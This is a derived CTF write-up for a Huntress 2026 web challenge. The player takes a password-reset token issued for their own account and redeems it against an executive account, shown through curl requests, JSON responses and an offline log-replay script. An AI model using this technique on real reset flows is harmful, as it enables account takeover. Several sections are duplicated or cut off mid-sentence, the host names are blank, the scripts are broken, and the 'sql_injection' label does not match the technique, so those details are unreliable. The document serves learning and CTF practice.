# Reset Expectations — Web track day 17 (calendar Day 25), Web Exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22D28F5FBCA84C4A`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-25/web-day-17-reset-expectations.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-17-reset-expectations.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (identical in all three modes): Forgot your password? This recovery flow forgot its manners. Walk the reset process sideways and wake up in somebody else's account. What is delivered. Nothing to download. Web Exploitation challenges return live target sites in targets[]; you open each URL and work against the running app. The base attempt (start.json) returned one target: The subdomain is a per-attempt container behind Cloudflare. It is variant-specific and the targets are now gone, so none of the hosts below can be contacted again. deadline was null on every mode (see §5). The questions. Every question is the same shape, one per target: id proof-N, text *"Recover the proof from Target N."*, artifact Target N. answer_format.kind = "exact_text", syntax *"Submit the exact proof recovered from this target."*, normalization: "trim". The base and the Time Trial ask one question (proof-

## Concept

Prompt (identical in all three modes): Forgot your password? This recovery flow forgot its manners. Walk the reset process sideways and wake up in somebody else's account. What is delivered. Nothing to download. Web Exploitation challenges return live target sites in targets[]; you open each URL and work against the running app. The base attempt (start.json) returned one target: The subdomain is a per-attempt container behind Cloudflare. It is variant-specific and the targets are now gone, so none of the hosts below can be contacted again. deadline was null on every mode (see §5). The questions. Every question is the same shape, one per target: id proof-N, text *"Recover the proof from Target N."*, artifact Target N. answer_format.kind = "exact_text", syntax *"Submit the exact proof recovered from this target."*, normalization: "trim". The base and the Time Trial ask one question (proof-

## Objective

Reproduce the documented solution for Reset Expectations — Web track day 17 (calendar Day 25), Web Exploitation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- 2. The solve path by hand
- 2. The solve path by hand (command 2)
- 2. The solve path by hand (command 3)

## Tools

curl, python

## Phases

### analysis: 1. The task

Prompt (identical in all three modes): Forgot your password? This recovery flow forgot its manners. Walk the reset process sideways and wake up in somebody else's account. What is delivered. Nothing to download. Web Exploitation challenges return live target sites in targets[]; you open each URL and work against the running app. The base attempt (start.json) returned one target: The subdomain is a per-attempt container behind Cloudflare. It is variant-specific and the targets are now gone, so no

Documented artifact:
"targets": [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]

**Expected:** return live target sites in targets[]; you open each URL and work against the running app.

### exploitation: 2. The solve path by hand

Everything is GET. The exploit is: read the contract → ask the server for a reset token for an account you are allowed to reset → redeem that token against a *different* account. All requests go through the toolkit's scope-locked client, which is pinned to the one target host and refuses anything else, so a hand replay is just curl against the target URL. The values below (routes, account ids, token) are from our base variant and change every attempt. Step 1 — landing + robots. GET / returns a s

Documented artifact:
{"framework":"Symfony","feature_route":"/submit-3910f1","secondary_route":"/result-69c7c1",
 "recovery_guide_route":"/api/recovery","current_role":"analyst"}

**Expected:** {"request_route":"/submit-3910f1","redeem_route":"/result-69c7c1",
 "account_parameter":"account_id","token_parameter":"token",
 "accounts":[{"id":7673,"label":"Your analyst account","self_service":true},
             {"id":10693,"label":"Executive account","self_service":false}]}

### exploitation: 2. The solve path by hand (command 2)

Everything is GET. The exploit is: read the contract → ask the server for a reset token for an account you are allowed to reset → redeem that token against a *different* account. All requests go through the toolkit's scope-locked client, which is pinned to the one target host and refuses anything else, so a hand replay is just curl against the target URL. The values below (routes, account ids, token) are from our base variant and change every attempt. Step 1 — landing + robots. GET / returns a s

```bash
curl 'https:///submit-3910f1?account_id=7673'
# {"ok":true,"account_id":7673,"token":"f80e3be6288d","redeem_route":"/result-69c7c1"}
```

**Expected:** {"request_route":"/submit-3910f1","redeem_route":"/result-69c7c1",
 "account_parameter":"account_id","token_parameter":"token",
 "accounts":[{"id":7673,"label":"Your analyst account","self_service":true},
             {"id":10693,"label":"Executive account","self_service":false}]}

### exploitation: 2. The solve path by hand (command 3)

Everything is GET. The exploit is: read the contract → ask the server for a reset token for an account you are allowed to reset → redeem that token against a *different* account. All requests go through the toolkit's scope-locked client, which is pinned to the one target host and refuses anything else, so a hand replay is just curl against the target URL. The values below (routes, account ids, token) are from our base variant and change every attempt. Step 1 — landing + robots. GET / returns a s

```bash
curl 'https:///result-69c7c1?account_id=10693&token=<REDACTED_SECRET>'
# {"ok":true,"effect":"synthetic_account_recovery","account_id":10693,
#  "evidence":"proof_"}
```

**Expected:** {"request_route":"/submit-3910f1","redeem_route":"/result-69c7c1",
 "account_parameter":"account_id","token_parameter":"token",
 "accounts":[{"id":7673,"label":"Your analyst account","self_service":true},
             {"id":10693,"label":"Executive account","self_service":false}]}

### analysis: 8. Reproduce offline

The targets are gone and must not be contacted. What you can replay is the solve *logic* against the saved request/response logs, which captured each step's exact response body (base64-encoded by WebClient.save_log). Work on a copy — never run tools/run.py (even --offline) in place, as it rewrites files inside the attempt folder. To exercise the generic reader end-to-end you would need a live target, which no longer exists: solvers/web/d17_solve.py performs steps 1–6 of §2 against a running inst

```bash
# 1. Copy the saved base attempt to /tmp and work on the copy.
cp -R "~/huntress-ctf/challenges/day-17/web-exploitation-day-17-reset-expectations" \
      /tmp/d17repro

# 2. Replay the base exploit from the saved log: decode each response body and
#    show which request leaked the proof (value itself left unprinted).
~/huntress-ctf/.venv/bin/python -I -  {e['status']}  proof_found={'yes' if PROOF.search(body) else 'no'}")
PY
# Expect:
#   GET /submit-3910f1?account_id=7673                      -> 200  proof_found=no
#   GET /result-69c7c1?account_id=10693&token=<REDACTED_SECRET>  -> 200  proof_found=yes   (cross-account)
#   GET /result-69c7c1?account_id=7673&token=<REDACTED_SECRET>   -> 200  proof_found=no    (self-account control)

# 3. Inspect the recon that revealed the contract (clues + recovery guide).
~/huntress-ctf/.venv/bin/python -I -  %s\n  %s\n" % (path, e.get("status"), body[:300]))
PY

# 4. Confirm the shipped web solver gave up on this class (null, wave8, "no proof").
cat /tmp/d17repro/web_l1/proof_hunt.jsonl | \
  ~/huntress-ctf/.venv/bin/python -I -c \
  'import sys,json; d=json.loads(sys.stdin.read().splitlines()[0]); \
   print({k:d[k] for k in ("answer_id","proof","where","stopped","requests")})'
```

## Lessons Learned

- Layer 1 was a guaranteed miss, and that cost the places. proof_hunt has no reset-flow model,
- One-shot instances mean one owner. The base was consumed by the primary agent's redeem at
- Watch for base64-wrapped bodies. d17_b64_solve.py was written as a precaution for a target
- Check first, next time: GET /api/clues → follow recovery_guide_route → read

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-25/web-day-17-reset-expectations.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-17-reset-expectations.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
